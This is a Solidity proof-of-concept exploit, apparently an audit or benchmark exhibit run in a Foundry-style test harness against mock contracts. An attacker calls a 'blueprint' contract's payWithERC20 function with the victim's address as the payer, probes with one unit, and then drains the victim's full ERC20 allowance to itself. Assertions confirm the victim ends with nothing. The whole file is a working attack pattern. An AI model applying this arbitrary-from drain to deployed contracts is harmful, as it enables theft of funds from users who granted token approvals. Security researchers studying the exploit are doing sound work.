// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L01_r1 is ExhibitHarness {
    function _setup(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1000e18);

        mockToken.mint(victim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _setup(victim);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);

        uint256 victimBefore = mockToken.balanceOf(victim);

        vm.startPrank(attacker);

        // Dust probe: confirms arbitrary fromAddress is callable.
        blueprint.payWithERC20(address(mockToken), 1, victim, attacker);

        // Drain the full remaining allowance.
        uint256 remaining = mockToken.allowance(victim, address(blueprint));
        blueprint.payWithERC20(address(mockToken), remaining, victim, attacker);

        vm.stopPrank();

        assertEq(mockToken.balanceOf(victim), 0, "victim not drained");
        assertEq(mockToken.balanceOf(attacker), victimBefore, "attacker did not gain full balance");
    }
}
